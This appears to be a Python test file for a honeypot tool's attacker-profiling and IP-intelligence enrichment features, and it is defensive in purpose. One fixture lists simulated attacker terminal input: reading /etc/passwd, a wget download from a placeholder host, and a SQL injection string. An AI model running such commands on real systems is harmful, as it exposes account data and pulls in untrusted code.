"""Tests for attacker skill profiling and OSINT enrichment."""
from __future__ import annotations

from datetime import datetime, timedelta, timezone

from app import intel, profiling


def mk(gaps, types, details=None):
    stamp = datetime(2026, 1, 1, tzinfo=timezone.utc)
    out = []
    for idx, event_type in enumerate(types):
        stamp += timedelta(seconds=gaps[idx])
        item_details = (details or [{}] * len(types))[idx]
        out.append(
            {
                "ts": stamp.isoformat(timespec="milliseconds"),
                "event_type": event_type,
                "details": item_details,
                "asset": f"a{idx % 4}",
            }
        )
    return out


def test_bot():
    profile = profiling.profile(
        mk(
            [0, 0.4, 0.4, 0.4, 0.4, 0.4],
            ["login_attempt"] * 6,
            [{"username": f"u{i}"} for i in range(6)],
        )
    )
    assert profile["label"] == "Automated Bot"
    assert profile["evidence"]


def test_operator():
    cmds = [
        "whoami",
        "uname -a",
        "cat /etc/passwd",
        "wget http://x/y",
        "SELECT 1 OR 1=1--",
        "sudo ls",
    ]
    profile = profiling.profile(
        mk(
            [0, 3, 9, 2.5, 14, 21],
            ["terminal_command"] * 6,
            [{"command": c} for c in cmds],
        )
    )
    assert profile["label"] == "Targeted Human Operator"


def test_too_little_data():
    assert profiling.profile(mk([0, 1], ["page_probe"] * 2))["label"] == "Insufficient data"


def test_intel_skips_private_and_parses():
    assert not intel.is_public("10.0.0.1")
    assert not intel.is_public("203.0.113.5")
    assert intel.is_public("8.8.8.8")
    assert (
        intel.parse_abuseipdb(
            {"data": {"abuseConfidenceScore": 77, "countryCode": "RU", "isp": "X"}}
        )["abuse_score"]
        == 77
    )
    assert (
        intel.parse_virustotal(
            {"data": {"attributes": {"asn": 15169, "last_analysis_stats": {"malicious": 3}}}}
        )["asn"]
        == "AS15169"
    )
    assert intel.parse_shodan({"org": "O", "ports": [22, 80]})["ports"] == [22, 80]


def test_enrich_with_fake_http(app):
    cfg = {"ABUSEIPDB_KEY": "a", "VT_KEY": None, "SHODAN_KEY": None}
    with app.app_context():
        data = intel.enrich(
            "8.8.8.8",
            cfg,
            get=lambda _u, _h: {"data": {"abuseConfidenceScore": 90, "countryCode": "US"}},
        )
        assert data["abuse_score"] == 90
        assert intel.cached("8.8.8.8")["country"] == "US"
        assert intel.enrich("10.1.1.1", cfg, get=lambda _u, _h: 1 / 0) is None
